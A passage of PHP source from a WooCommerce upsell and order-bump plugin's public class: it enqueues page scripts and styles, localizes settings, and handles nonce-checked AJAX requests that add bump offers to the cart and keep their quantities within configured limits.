<?php
/**
 * Exit if accessed directly.
 *
 * @since      1.0.0
 * @package    Upsell_Order_Bump_Offer_For_Woocommerce
 * @subpackage Upsell_Order_Bump_Offer_For_Woocommerce/includes
 * @author     WP Swings <webmaster@wpswings.com>
 */

if ( ! defined( 'ABSPATH' ) ) {
	exit;
}

/**
 * The public-facing functionality of the plugin.
 *
 * @link       https://wpswings.com/?utm_source=wpswings-official&utm_medium=order-bump-org-backend&utm_campaign=official
 * @since      1.0.0
 *
 * @package    Upsell_Order_Bump_Offer_For_Woocommerce
 * @subpackage Upsell_Order_Bump_Offer_For_Woocommerce/public
 */

use Automattic\WooCommerce\Utilities\OrderUtil;

/**
 * The public-facing functionality of the plugin.
 *
 * Defines the plugin name, version, and two examples hooks for how to
 * enqueue the public-facing stylesheet and JavaScript.
 *
 * @package    Upsell_Order_Bump_Offer_For_Woocommerce
 * @subpackage Upsell_Order_Bump_Offer_For_Woocommerce/public
 * @author     WP Swings <webmaster@wpswings.com>
 */
class Upsell_Order_Bump_Offer_For_Woocommerce_Public {

	/**
	 * The ID of this plugin.
	 *
	 * @since    1.0.0
	 * @var      string    $plugin_name    The ID of this plugin.
	 */
	private $plugin_name;

	/**
	 * The version of this plugin.
	 *
	 * @since    1.0.0
	 * @var      string    $version    The current version of this plugin.
	 */
	private $version;

	/**
	 * Orders claimed by this request while an offer is accepted or declined.
	 *
	 * @var array
	 */
	private $offer_claims = array();

	/**
	 * Initialize the class and set its properties.
	 *
	 * @since    1.0.0
	 * @param      string $plugin_name       The name of the plugin.
	 * @param      string $version    The version of this plugin.
	 */
	public function __construct( $plugin_name, $version ) {

		$this->plugin_name = $plugin_name;
		$this->version     = $version;
	}

	/**
	 * Register the stylesheets for the public-facing side of the site.
	 *
	 * @since    1.0.0
	 */
	public function enqueue_styles() {
		/**
		   * This function is provided for demonstration purposes only.
		   *
		   * An instance of this class should be passed to the run() function
		   * defined in Upsell_Order_Bump_Offer_For_Woocommerce_Loader as all of the hooks are defined
		   * in that particular class.
		   *
		   * The Upsell_Order_Bump_Offer_For_Woocommerce_Loader will then create the relationship
		   * between the defined hooks and the functions defined in this
		   * class.
		   */
		global $post;
		$shortcode_name = 'wps_bump_offer_shortcode';
		if ( null !== $post ) {
			$wps_is_shortcode = has_shortcode( $post->post_content, $shortcode_name );
			WC()->session->set( 'wps_is_shortcode', $wps_is_shortcode );
		} else {
			$wps_is_shortcode = false;
		}
		$wps_tofw_shortcode = false;
		if ( shortcode_exists( 'wps_bump_offer_shortcode' ) ) {
			$wps_tofw_shortcode = true;
		}

		wp_enqueue_style( $this->plugin_name . 'recommendated_popup', plugin_dir_url( __FILE__ ) . 'css/wps-recommendation-popup.css', array(), $this->version, 'all' );

		if ( is_checkout() || is_cart() || $wps_is_shortcode || $wps_tofw_shortcode ) {
			wp_enqueue_style( $this->plugin_name . '_slick_css', plugin_dir_url( __FILE__ ) . 'css/slick.min.css', array(), $this->version, 'all' );
			wp_enqueue_style( $this->plugin_name, plugin_dir_url( __FILE__ ) . 'css/upsell-order-bump-offer-for-woocommerce-public.css', array(), time(), 'all' );

			// Cart / Checkout blocks: the bump is moved into place by JS after the
			// block hydrates. Keep it hidden until then so it doesn't jump on load.
			// Check the page being viewed ( not the WooCommerce cart/checkout page setting ),
			// so classic [woocommerce_cart] / [woocommerce_checkout] pages are never hidden.
			$wps_is_block_page = false;
			$wps_current_page  = get_queried_object_id();
			if ( is_cart() ) {
				$wps_is_block_page = $wps_current_page && has_block( 'woocommerce/cart', $wps_current_page );
			} elseif ( is_checkout() && ! is_wc_endpoint_url( 'order-received' ) ) {
				$wps_is_block_page = $wps_current_page && has_block( 'woocommerce/checkout', $wps_current_page );
			}
			if ( $wps_is_block_page ) {
				wp_add_inline_style( $this->plugin_name, '.wrapup_order_bump:not(.wps-ubo-placed){display:none !important;}' );
			}
		}

		wp_enqueue_style( $this->plugin_name . 'one-click-front', plugin_dir_url( __FILE__ ) . 'css/woocommerce_one_click_upsell_funnel_pro-public.css', array(), $this->version, 'all' );
	}

	/**
	 * Register the JavaScript for the public-facing side of the site.
	 *
	 * @since    1.0.0
	 */
	public function enqueue_scripts() {
		 /**
		 * This function is provided for demonstration purposes only.
		 *
		 * An instance of this class should be passed to the run() function
		 * defined in Upsell_Order_Bump_Offer_For_Woocommerce_Loader as all of the hooks are defined
		 * in that particular class.
		 *
		 * The Upsell_Order_Bump_Offer_For_Woocommerce_Loader will then create the relationship
		 * between the defined hooks and the functions defined in this
		 * class.
		 */
		global $post;
		$shortcode_name = 'wps_bump_offer_shortcode';
		if ( null !== $post ) {
			$wps_is_shortcode = has_shortcode( $post->post_content, $shortcode_name );
		} else {
			$wps_is_shortcode = false;
		}

		$wps_tofw_shortcode = false;
		if ( shortcode_exists( 'wps_bump_offer_shortcode' ) ) {
				$wps_tofw_shortcode = true;
		}

		// Js For One CLick Upsell Start.
		wp_enqueue_script( 'wps-upsell-sweet-alert-js', plugin_dir_url( __FILE__ ) . 'js/sweet-alert.js', array(), '2.1.2', false );
		// Only enqueue on the Checkout page.
		if ( is_checkout() || is_cart() || $wps_is_shortcode || $wps_tofw_shortcode ) {

			$wps_is_checkout_page = false;
			$wps_popup_body_class = 'No';
			$wps_ubo_timer_evegreen_countdown = array();
			$wps_traditional_checkout = false;
			$wps_traditional_cart = false;
			// To check the checkout page is there or not for jquery.
			if ( ( function_exists( 'is_checkout' ) || is_checkout() ) || ( function_exists( 'is_cart' ) || is_cart() ) || $wps_is_shortcode ) {
				$wps_is_checkout_page = true;
			}

			// To Check whther checkout or cart block Start Here.

			// Get the ID of the selected checkout page from WooCommerce settings.
			$checkout_page_id = get_option( 'woocommerce_checkout_page_id' );

			// Get the content of the checkout page.
			$checkout_page_content = get_post_field( 'post_content', $checkout_page_id );

			// Check if the content contains a class associated with the block editor.
			if ( strpos( $checkout_page_content, 'wp-block-woocommerce-checkout' ) !== false ) {
				$wps_traditional_checkout = true;
			} else {
				$wps_traditional_checkout = false;
			}

			// Get the ID of the selected cart page from WooCommerce settings.
			$cart_page_id = get_option( 'woocommerce_cart_page_id' );

			// Get the content of the checkout page.
			$cart_page_content = get_post_field( 'post_content', $cart_page_id );

			// Check if the content contains a class associated with the block editor.
			if ( strpos( $cart_page_content, 'wp-block-woocommerce-cart' ) !== false ) {
				$wps_traditional_cart = true;
			} else {
				$wps_traditional_cart = false;
			}
			// To Check whther checkout or cart block End Here.

			$current_theme = wp_get_theme();
			$wps_silde_cart_plgin = false;
			if ( is_plugin_active( 'side-cart-woocommerce/xoo-wsc-main.php' ) ) {

				$wps_silde_cart_plgin = true;
			}

			// Enable the bump offer with or without pop-up.
			$wps_ubo_global_options = get_option( 'wps_ubo_global_options', wps_ubo_lite_default_global_options() );
			$wps_bump_target_popup_bump = ! empty( $wps_ubo_global_options['wps_bump_popup_bump_offer'] ) ? $wps_ubo_global_options['wps_bump_popup_bump_offer'] : 'on';
			if ( 'without_popup' == $wps_bump_target_popup_bump ) {
				$wps_popup_body_class = 'yes';
			}

			// Enable the popup exit intent.
			$wps_bump_popup_exit_intent = ! empty( $wps_ubo_global_options['wps_ubo_enable_popup_exit_intent'] ) ? $wps_ubo_global_options['wps_ubo_enable_popup_exit_intent'] : 'on';

			// Public Script.
			wp_enqueue_script( 'wps-ubo-lite-public-script', plugin_dir_url( __FILE__ ) . 'js/wps_ubo_lite_public_script.js', array( 'jquery', 'wp-element', 'wp-plugins', 'wp-data', 'wc-blocks-checkout' ), time(), false );
			wp_enqueue_script( 'wps-ubo-lite-public-script-new', plugin_dir_url( __FILE__ ) . 'js/wps_ubo_lite_public_script_new_template.js', array( 'jquery' ), $this->version, false );

			// Checkout Block and Cart block Comaptibility.
			$wps_ubo_global_options = get_option( 'wps_ubo_global_options', array() );
			$bump_offer_location = ! empty( $wps_ubo_global_options['wps_ubo_offer_location'] ) ? $wps_ubo_global_options['wps_ubo_offer_location'] : '_before_order_summary';
			$bump_cart_offer_location = ! empty( $wps_ubo_global_options['wps_enable_cart_upsell_location'] ) ? $wps_ubo_global_options['wps_enable_cart_upsell_location'] : '';
			$bump_cart_offer_enable = ! empty( $wps_ubo_global_options['wps_enable_cart_upsell_feature'] ) ? $wps_ubo_global_options['wps_enable_cart_upsell_feature'] : '';

			// Localizing Array.
			$local_arr = array(
				'ajaxurl'     => admin_url( 'admin-ajax.php' ),
				'mobile_view' => wp_is_mobile(),
				'auth_nonce'  => wp_create_nonce( 'wps_ubo_lite_nonce' ),
				'current_theme' => $current_theme->get( 'Name' ),
				'wps_silde_cart_plgin_active' => $wps_silde_cart_plgin,
				'is_checkout_page' => $wps_is_checkout_page,
				'wps_popup_body_class' => $wps_popup_body_class,
				'wps_popup_exit_intent' => $wps_bump_popup_exit_intent,
				'wps_order_bump_location_on_checkout' => $bump_offer_location,
				'wps_order_bump_location_on_cart' => $bump_cart_offer_location,
				'wps_enable_cart_upsell' => $bump_cart_offer_enable,
				'wps_is_checkout_block_use' => $wps_traditional_checkout,
				'wps_is_cart_block_use' => $wps_traditional_cart,
				'wps_popup_type' => get_option( 'wps_ubo_popup_type', 'lightbox' ),
				'wps_delay_time' => get_option( 'wps_ubo_popup_delay', 3 ),

			);

			// Timer Functionality starts.
			if ( isset( WC()->session ) && ! empty( WC()->session->get( 'encountered_bump_array' ) ) ) {

				$wps_upsell_bumps_list = get_option( 'wps_ubo_bump_list', array() );

				$wps_ubo_timer_countdown   = array();

				$encountered_order_bump_id = WC()->session->get( 'encountered_bump_array' );
				// To fetch the countdown timer for the encountered bump.
				if ( ! empty( $encountered_order_bump_id ) && ! empty( $wps_upsell_bumps_list ) && ( is_array( $encountered_order_bump_id ) || is_object( $encountered_order_bump_id ) ) ) {
					foreach ( $encountered_order_bump_id as $key => $order_bump_id ) {
						if ( ! empty( $wps_upsell_bumps_list[ $order_bump_id ]['wps_ubo_offer_timer'] ) && 'yes' === $wps_upsell_bumps_list[ $order_bump_id ]['wps_ubo_offer_timer'] ) {
							$wps_ubo_timer_countdown[ $order_bump_id ] = array(
								'enabled' => 'yes',
								'counter' => ! empty( $wps_upsell_bumps_list[ $order_bump_id ]['wps_upsell_bump_offer_timer'] ) ? $wps_upsell_bumps_list[ $order_bump_id ]['wps_upsell_bump_offer_timer'] : '',
							);
						} elseif ( ! empty( $wps_upsell_bumps_list[ $order_bump_id ]['wps_evergreen_timer_switch'] ) && 'yes' === $wps_upsell_bumps_list[ $order_bump_id ]['wps_evergreen_timer_switch'] ) {
							$wps_ubo_timer_evegreen_countdown[ $order_bump_id ] = array(
								'enabled' => 'yes',
								'evegreen_counter' => ! empty( $wps_upsell_bumps_list[ $order_bump_id ]['wps_upsell_bump_offer_evergreen_timer'] ) ? $wps_upsell_bumps_list[ $order_bump_id ]['wps_upsell_bump_offer_evergreen_timer'] : '',
							);
						}
					}
				} elseif ( empty( $encountered_order_bump_id ) ) {
					$encountered_order_bump_id = 'reload';
				}
			}
			if ( ! empty( $encountered_order_bump_id ) ) {
				$local_arr['check_if_reload'] = $encountered_order_bump_id;
			} else {
				$local_arr['check_if_reload'] = 'reload';
			}
			if ( ! empty( $wps_ubo_timer_countdown ) ) {
				$local_arr['timer'] = $wps_ubo_timer_countdown;
			}
			$local_arr['evergreen_timer'] = $wps_ubo_timer_evegreen_countdown;
			// Timer Functionality ends.

			wp_localize_script(
				'wps-ubo-lite-public-script',
				'wps_ubo_lite_public',
				$local_arr
			);
			wp_localize_script(
				'wps-ubo-lite-public-script-new',
				'wps_ubo_lite_public_new',
				$local_arr
			);
			// Do not work in mobile-view mode.
			if ( ! wp_is_mobile() ) {

				wp_enqueue_script( 'zoom-script', plugins_url( '/js/zoom-script.js', __FILE__ ), array( 'jquery' ), $this->version, true );
			}

			wp_enqueue_script( 'script_slick_js', plugins_url( '/js/slick.min.js', __FILE__ ), array( 'jquery' ), $this->version, true );
		}
		if ( is_product() ) {
			$wps_plugin_list = get_option( 'active_plugins' );
			$wps_is_pro_active = false;
			$wps_plugin = 'upsell-order-bump-offer-for-woocommerce-pro/upsell-order-bump-offer-for-woocommerce-pro.php';
			if ( in_array( $wps_plugin, $wps_plugin_list ) ) {
				$wps_is_pro_active = true;
			}

			$wps_is_recommendation_enable = get_post_meta( get_the_ID(), 'is_recommendation_enable' );
			$wps_selected_recommendated_product = get_post_meta( get_the_ID(), 'wps_recommendated_product_ids' );

			if ( ! empty( $wps_is_recommendation_enable ) && ( true == $wps_is_pro_active ) ) {
				if ( ( 'yes' == $wps_is_recommendation_enable[0] ) && isset( $wps_is_recommendation_enable[0] ) && ! empty( $wps_selected_recommendated_product ) && is_array( $wps_selected_recommendated_product ) && isset( $wps_selected_recommendated_product ) ) {
					// Localizing Array.
					$local_arr = array(
						'ajaxurl'     => admin_url( 'admin-ajax.php' ),
						'mobile_view' => wp_is_mobile(),
						'auth_nonce'  => wp_create_nonce( 'wps_ubo_lite_nonce_recommend' ),
						'product_id'  => get_the_ID(),
					);

					// Public facing regarding popup.
					wp_enqueue_script( 'wps-ubo-lite-public-script-for-recommdation', plugin_dir_url( __FILE__ ) . 'js/wps_ubo_lite_recommdation_popup.js', array( 'jquery' ), $this->version, false );
					wp_localize_script(
						'wps-ubo-lite-public-script-for-recommdation',
						'wps_ubo_lite_public_recommendated',
						$local_arr
					);
				}
			}
		}

		if ( is_cart() ) {
			$wps_plugin_list = get_option( 'active_plugins' );
			$wps_is_pro_active = false;
			$wps_plugin = 'upsell-order-bump-offer-for-woocommerce-pro/upsell-order-bump-offer-for-woocommerce-pro.php';
			if ( in_array( $wps_plugin, $wps_plugin_list ) ) {
				$wps_is_pro_active = true;
			}

			// Localizing Array.
			$local_arr = array(
				'ajaxurl'     => admin_url( 'admin-ajax.php' ),
				'auth_nonce'  => wp_create_nonce( 'wps_ubo_lite_nonce_recommend' ),
			);

			if ( true == $wps_is_pro_active ) {
				// Public facing regarding popup.
				wp_enqueue_script( 'wps-ubo-lite-public-script-for-cart', plugin_dir_url( __FILE__ ) . 'js/wps_ubo_lite_public_cart_script.js', array( 'jquery' ), $this->version, false );
				wp_localize_script(
					'wps-ubo-lite-public-script-for-cart',
					'wps_ubo_lite_public_cart',
					$local_arr
				);
			}
		}

		// JS Enqueue For The Product Page.
		// Localizing Array.
		$local_arr = array(
			'ajaxurl'     => admin_url( 'admin-ajax.php' ),
			'mobile_view' => wp_is_mobile(),
			'auth_nonce'  => wp_create_nonce( 'wps_ubo_lite_nonce_recommend' ),
			'product_id'  => get_the_ID(),
		);

		// Public facing regarding popup.
		wp_enqueue_script( 'wps-ubo-lite-public-script-for-fbt', plugin_dir_url( __FILE__ ) . 'js/wps_ubo_lite_fbt.js', array( 'jquery' ), time(), false );
		wp_localize_script(
			'wps-ubo-lite-public-script-for-fbt',
			'wps_ubo_lite_public_fbt',
			$local_arr
		);

		wp_enqueue_script( 'woocommerce-one-click-upsell-public-script-lite', plugin_dir_url( __FILE__ ) . 'js/woocommerce-oneclick-upsell-funnel-public.js', array( 'jquery' ), $this->version, true );

		$show_upsell_loader = false;

		// Add Upsell loader only when Live Offer or admin view.
		if ( $this->validate_shortcode() ) {

			$show_upsell_loader    = true;
			$upsell_global_options = get_option( 'wps_upsell_lite_global_options', array() );

			$upsell_loader_redirect_link = ! empty( $upsell_global_options['upsell_actions_message'] ) ? sanitize_text_field( $upsell_global_options['upsell_actions_message'] ) : '';
		}

		if ( ! wps_is_plugin_active_with_version( 'upsell-order-bump-offer-for-woocommerce-pro/upsell-order-bump-offer-for-woocommerce-pro.php', '3.0.0' ) ) {
			wp_localize_script(
				'woocommerce-one-click-upsell-public-script-lite',
				'wps_upsell_public',
				array(
					'alert_preview_title'    => esc_html__( 'One Click Upsell', 'upsell-order-bump-offer-for-woocommerce' ),
					'alert_preview_content'  => esc_html__( 'This is Preview Mode, please checkout to see Live Offers.', 'upsell-order-bump-offer-for-woocommerce' ),
					'show_upsell_loader'     => $show_upsell_loader,
					'upsell_actions_message' => ! empty( $show_upsell_loader ) ? $upsell_loader_redirect_link : '',
				)
			);
		}

		// Treat as upsell page only when the request carries a valid funnel offer nonce.
		$is_upsell_page = false;
		if ( isset( $_GET['ocuf_ns'] ) ) {
			$upsell_offer_nonce = sanitize_text_field( wp_unslash( $_GET['ocuf_ns'] ) );
			$is_upsell_page     = (bool) wp_verify_nonce( $upsell_offer_nonce, 'funnel_offers' );
		}

		if ( ! empty( $is_upsell_page ) && ! wps_is_plugin_active_with_version( 'upsell-order-bump-offer-for-woocommerce-pro/upsell-order-bump-offer-for-woocommerce-pro.php', '3.0.0' ) ) {
			$upsell_global_options = get_option( 'wps_upsell_lite_global_options', array() );
			$upsell_skip_function = ! empty( $upsell_global_options['wps_wocuf_pro_skip_exit_intent_toggle'] ) ? sanitize_text_field( $upsell_global_options['wps_wocuf_pro_skip_exit_intent_toggle'] ) : '';
			$upsell_exit_intent_message = __( 'Enhance your shopping experience! Explore additional products at a discount before you exit.', 'upsell-order-bump-offer-for-woocommerce' );

			wp_enqueue_script( 'woocommerce-one-click-upsell-public-exit-intent-script-lite', plugin_dir_url( __FILE__ ) . 'js/woocommerce-one-click-upsell-funnel-public-exit-intent_lite.js', array( 'jquery' ), $this->version, true );

			wp_localize_script(
				'woocommerce-one-click-upsell-public-exit-intent-script-lite',
				'wps_upsell_public_exit',
				array(
					'skip_enabled'           => $upsell_skip_function,
					'skip_message'           => $upsell_exit_intent_message,
				)
			);
		}
	}

	/**
	 * Add custom hook to show offer bump after payment gateways but before
	 * terms as one is not provided by Woocommerce.
	 *
	 * @param    string $template_name       Get checkout page template.
	 * @param    string $template_path       Get checkout page template path.
	 * @since    1.0.0
	 */
	public function add_bump_offer_custom_hook( $template_name, $template_path ) {

		if ( 'checkout/terms.php' === $template_name ) {

			do_action( 'wps_ubo_after_pg_before_terms' );

			remove_action( 'woocommerce_before_template_part', array( $this, 'add_bump_offer_custom_hook' ), 10 );
		}
	}

	/**
	 * Register the Filter for the public-facing side of the site.
	 *
	 * @since    1.0.0
	 */
	public function show_offer_bump() {
		 /**
		 * This adds the bump to checkout page.
		 */
		if ( function_exists( 'is_checkout' ) && is_checkout() ) {

			require_once plugin_dir_path( __FILE__ ) . '/partials/upsell-order-bump-offer-for-woocommerce-public-display.php';
		}
	}

	/**
	 * Register the shortcode for the public-facing side of the site.
	 *
	 * @since    2.2.9
	 */
	public function wps_show_offer_bump_shortcode() {
		add_shortcode( 'wps_bump_offer_shortcode', array( $this, 'wps_bump_offer_shortcode_callback' ) );
	}

	/**
	 * Shortcode Callback for the public-facing side of the site.
	 *
	 * @since    2.2.9
	 */
	public function wps_bump_offer_shortcode_callback() {
		if ( ! is_admin() ) {
			ob_start();
			require_once plugin_dir_path( __FILE__ ) . '/partials/upsell-order-bump-offer-for-woocommerce-public-display.php';
			?>
			<?php
			return ob_get_clean();
		}
	}

	/**
	 * Register the Filter for the public-facing side of the site.
	 *
	 * @since    1.0.0
	 */
	public function show_offer_bump_on_cart() {
		 /**
		 * This adds the bump to cart page.
		 */
		if ( function_exists( 'is_cart' ) && is_cart() ) {
			$wps_ubo_global_options = get_option( 'wps_ubo_global_options', array() );

			// Check cart upsell enabled.
			$wps_enable_cart_upsell_feature = ! empty( $wps_ubo_global_options['wps_enable_cart_upsell_feature'] ) ? $wps_ubo_global_options['wps_enable_cart_upsell_feature'] : 'on';
			if ( 'on' == $wps_enable_cart_upsell_feature ) {
				require_once plugin_dir_path( __FILE__ ) . '/partials/upsell-order-bump-offer-for-woocommerce-public-display.php';
			}
		}
	}

	/**
	 * Sync the quantity of a bump offer that is already in the cart
	 * ( customer changed the variable quantity after ticking the offer ).
	 *
	 * @since    3.1.8
	 */
	public function wps_ubo_update_offer_quantity() {
		check_ajax_referer( 'wps_ubo_lite_nonce', 'nonce' );

		$bump_index    = ! empty( $_POST['bump_index'] ) ? sanitize_text_field( wp_unslash( $_POST['bump_index'] ) ) : '';
		$order_bump_id = ! empty( $_POST['order_bump_id'] ) ? absint( $_POST['order_bump_id'] ) : 0;
		$quantity      = ! empty( $_POST['wps_qty_variable'] ) ? absint( $_POST['wps_qty_variable'] ) : 0;

		if ( empty( $bump_index ) || empty( $quantity ) || ! WC()->session || ! WC()->cart ) {
			wp_send_json_error( 'invalid_request' );
		}

		$cart_item_key = wps_ubo_lite_get_offer_cart_item_key( str_replace( 'index_', '', $bump_index ), $order_bump_id );
		$cart_item     = ! empty( $cart_item_key ) ? WC()->cart->get_cart_item( $cart_item_key ) : array();

		// Only touch the cart line that this bump added.
		if ( empty( $cart_item ) || empty( $cart_item['wps_ubo_offer_product'] ) || absint( $cart_item['wps_ubo_bump_id'] ) !== $order_bump_id ) {
			wp_send_json_error( 'offer_not_in_cart' );
		}

		// Respect the bump's variable quantity settings.
		$wps_upsell_bumps_list = get_option( 'wps_ubo_bump_list', array() );
		$single_bump           = ! empty( $wps_upsell_bumps_list[ $order_bump_id ] ) ? $wps_upsell_bumps_list[ $order_bump_id ] : array();

		if ( empty( $single_bump['wps_upsell_enable_quantity'] ) || 'yes' !== $single_bump['wps_upsell_enable_quantity'] || empty( $single_bump['wps_upsell_offer_quantity_type'] ) || 'variable_q' !== $single_bump['wps_upsell_offer_quantity_type'] ) {
			wp_send_json_error( 'quantity_not_variable' );
		}

		$min_qty = ! empty( $single_bump['wps_upsell_bump_products_min_quantity'] ) ? absint( $single_bump['wps_upsell_bump_products_min_quantity'] ) : 1;
		$max_qty = ! empty( $single_bump['wps_upsell_bump_products_max_quantity'] ) ? absint( $single_bump['wps_upsell_bump_products_max_quantity'] ) : 0;

		if ( $quantity < $min_qty || ( $max_qty && $quantity > $max_qty ) ) {
			wp_send_json_error( 'out_of_range' );
		}

		WC()->cart->set_quantity( $cart_item_key, $quantity, true );

		wp_send_json_success( array( 'quantity' => $quantity ) );
	}

	/**
	 * Allowed quantity for a bump cart line, or null when the line is not a bump.
	 *
	 * @param array $cart_item Cart item.
	 * @param int   $requested Requested quantity.
	 * @return int|null
	 */
	private function bump_line_allowed_qty( $cart_item, $requested ) {
		if ( empty( $cart_item['wps_ubo_offer_product'] ) || empty( $cart_item['wps_ubo_bump_id'] ) ) {
			return null;
		}
		$bumps = get_option( 'wps_ubo_bump_list', array() );
		$bump  = isset( $bumps[ absint( $cart_item['wps_ubo_bump_id'] ) ] ) ? $bumps[ absint( $cart_item['wps_ubo_bump_id'] ) ] : array();
		return wps_ubo_lite_get_allowed_offer_qty( $bump, $requested );
	}

	/**
	 * Action: woocommerce_after_cart_item_quantity_update — keep a bump line within the
	 * bump's allowed quantity, whatever changed it ( cart form, Store API, other plugins ).
	 *
	 * @param string  $cart_item_key Cart item key.
	 * @param int     $quantity      New quantity.
	 * @param int     $old_quantity  Old quantity.
	 * @param WC_Cart $cart          Cart.
	 * @return void
	 */
	public function wps_ubo_clamp_bump_line_quantity( $cart_item_key, $quantity, $old_quantity = 0, $cart = null ) {
		$cart = $cart instanceof WC_Cart ? $cart : WC()->cart;
		if ( ! $cart || empty( $cart->cart_contents[ $cart_item_key ] ) ) {
			return;
		}
		$allowed = $this->bump_line_allowed_qty( $cart->cart_contents[ $cart_item_key ], $quantity );
		if ( null !== $allowed && (int) $quantity > 0 && $allowed !== (int) $quantity ) {
			// Set directly: calling set_quantity() here would run this hook again.
			$cart->cart_contents[ $cart_item_key ]['quantity'] = $allowed;
		}
	}

	/**
	 * Filter: woocommerce_store_api_product_quantity_editable — the block cart shows a bump
	 * line's quantity read-only ( it is changed from the bump's own quantity box ).
	 *
	 * @param bool       $editable  Editable.
	 * @param WC_Product $product   Product.
	 * @param array      $cart_item Cart item.
	 * @return bool
	 */
	public function wps_ubo_bump_line_quantity_editable( $editable, $product = null, $cart_item = array() ) {
		return is_array( $cart_item ) && ( ! empty( $cart_item['wps_ubo_offer_product'] ) || isset( $cart_item['_price'] ) ) ? false : $editable;
	}

	/**
	 * Add bump offer product to cart ( checkbox ).
	 *
	 * @since    1.0.0
	 */
	public function add_offer_in_cart() {
		// Nonce verification.
		check_ajax_referer( 'wps_ubo_lite_nonce', 'nonce' );

		// The id of the offer to be added.
		$bump_product_id = ! empty( $_POST['id'] ) ? sanitize_text_field( wp_unslash( $_POST['id'] ) ) : '';
		$bump_discounted_price = ! empty( $_POST['discount'] ) ? sanitize_text_field( wp_unslash( $_POST['discount'] ) ) : '';
		$bump_index            = ! empty( $_POST['bump_index'] ) ? sanitize_text_field( wp_unslash( $_POST['bump_index'] ) ) : '';
		$bump_target_cart_key  = ! empty( $_POST['bump_target_cart_key'] ) ? sanitize_text_field( wp_unslash( $_POST['bump_target_cart_key'] ) ) : '';
		$order_bump_id         = ! empty( $_POST['order_bump_id'] ) ? sanitize_text_field( wp_unslash( $_POST['order_bump_id'] ) ) : '';
		$smart_offer_upgrade   = ! empty( $_POST['smart_offer_upgrade'] ) ? sanitize_text_field( wp_unslash( $_POST['smart_offer_upgrade'] ) ) : '';
		$form_data             = ! empty( $_POST['form_data'] ) ? map_deep( wp_unslash( $_POST['form_data'] ), 'sanitize_text_field' ) : array();

		$wps_upsell_bumps_list = get_option( 'wps_ubo_bump_list', array() );
		$wps_single_bump_offer = $wps_upsell_bumps_list[ absint( $order_bump_id ) ];

		// Guest-submitted: keep only the fields this bump defines, as plain text.
		$form_data = wps_ubo_lite_sanitize_bump_meta_form( $form_data, $wps_single_bump_offer );

		// Now Fetch data via bump id.
		$wps_bump_discounted_price = $wps_single_bump_offer['wps_upsell_bump_offer_discount_price'] . '+' . $wps_single_bump_offer['wps_upsell_offer_price_type'];
		$wps_bump_product_id = $wps_single_bump_offer['wps_upsell_bump_products_in_offer'];
		$wps_smart_offer_upgrade = $wps_single_bump_offer['wps_ubo_offer_replace_target'];

		// Quantity of product.
		// Quantity from the bump's own settings ( fixed / variable within min-max ), never the raw
		// posted value: a discounted ( or prize-priced ) bump must not be bought in any quantity.
		$wps_qty_variable = wps_ubo_lite_get_allowed_offer_qty( $wps_single_bump_offer, ! empty( $_POST['wps_qty_variable'] ) ? absint( $_POST['wps_qty_variable'] ) : 1 );

		$active_plugin = get_option( 'active_plugins', false );
		if ( in_array( 'woo-gift-cards-lite/woocommerce_gift_cards_lite.php', $active_plugin, true ) && wps_ubo_lite_if_pro_exists() && ! empty( $form_data ) ) {
			$gift_card_form = array(
				'wps_wgm_to_email'      => '',
				'wps_wgm_from_name'     => '',
				'wps_wgm_message'       => '',
				'delivery_method'       => '',
				'wps_wgm_price'         => '',
				'wps_wgm_selected_temp' => '',
			);
			$gift_card_data = get_post_meta( $wps_bump_product_id, 'wps_wgm_pricing' );
			foreach ( $gift_card_data as $key => $value ) {
				$gift_card_form = array_merge(
					$gift_card_form,
					array(
						'wps_wgm_price'         => $value['default_price'],
						'wps_wgm_selected_temp' => $value['template'][0],
					)
				);
			}

			foreach ( $form_data as $key => $value ) {
				if ( 'from' === $value['name'] ) {
					$gift_card_form = array_merge( $gift_card_form, array( 'wps_wgm_from_name' => $value['value'] ) );
				} elseif ( 'gift message' === $value['name'] ) {
					$gift_card_form = array_merge( $gift_card_form, array( 'wps_wgm_message' => $value['value'] ) );
				} elseif ( 'mail to recepient' === $value['name'] ) {
					$gift_card_form = array_merge( $gift_card_form, array( 'wps_wgm_to_email' => $value['value'] ) );
				}
			}

			$cart_item_data = array(
				'wps_ubo_offer_product' => true,
				'wps_ubo_offer_index'   => $bump_index,
				'wps_ubo_bump_id'       => $order_bump_id,
				'wps_discounted_price'  => $wps_bump_discounted_price,
				'wps_ubo_target_key'    => $bump_target_cart_key,
				'flag_' . uniqid()      => true,
				'wps_ubo_meta_form'     => $form_data,
				'product_meta'          => array( 'meta_data' => $gift_card_form ),
			);
		} else {
			$cart_item_data = array(
				'wps_ubo_offer_product' => true,
				'wps_ubo_offer_index'   => $bump_index,
				'wps_ubo_bump_id'       => $order_bump_id,
				'wps_discounted_price'  => $wps_bump_discounted_price,
				'wps_ubo_target_key'    => $bump_target_cart_key,
				'flag_' . uniqid()      => true,
				'wps_ubo_meta_form'     => $form_data,
			);
		}

		$_product = wc_get_product( $wps_bump_product_id );

		$added = 'added';

		if ( wps_ubo_lite_reload_required_after_adding_offer( $_product ) ) {

			$added = 'subs_reload';
		}

		if ( ! empty( $_product ) && $_product->has_child() ) {

			// Generate default price html.
			$bump_price_html = wps_ubo_lite_custom_price_html( $wps_bump_product_id, $wps_bump_discounted_price );

			$response = array(
				'key'     => 'true',
				'message' => $bump_price_html,
			);

			// Now we have to add a pop up.
			echo wp_json_encode( $response );
		} elseif ( ! empty( $_product ) ) {

			// If simple product or any single variations.
			// Add to cart the same.

			// The bump is already in the cart ( repeated / double-clicked request ): keep one
			// line at the allowed quantity instead of stacking more lines at the offer price.
			$wps_existing_key = wps_ubo_lite_get_offer_cart_item_key( str_replace( 'index_', '', $bump_index ), $order_bump_id );
			if ( ! empty( $wps_existing_key ) ) {
				WC()->cart->set_quantity( $wps_existing_key, $wps_qty_variable, true );
				WC()->session->set( 'bump_offer_status', 'added' );
				WC()->session->set( "bump_offer_status_$bump_index", $wps_existing_key );
				echo wp_json_encode( $added );
				wp_die();
			}

			$bump_offer_cart_item_key = WC()->cart->add_to_cart( $wps_bump_product_id, $quantity = $wps_qty_variable, $variation_id = 0, $variation = array(), $cart_item_data );

			// Add Order Bump Offer Accept Count for the respective Order Bump.
			$sales_by_bump = new Wps_Upsell_Order_Bump_Report_Sales_By_Bump( $order_bump_id );
			$sales_by_bump->add_offer_accept_count();

			if ( is_plugin_active( 'upsell-order-bump-offer-for-woocommerce-pro/upsell-order-bump-offer-for-woocommerce-pro.php' ) ) {

				$sales_by_bump->add_offer_accept_count_pro();
			}

			WC()->session->set( 'bump_offer_status', 'added' );
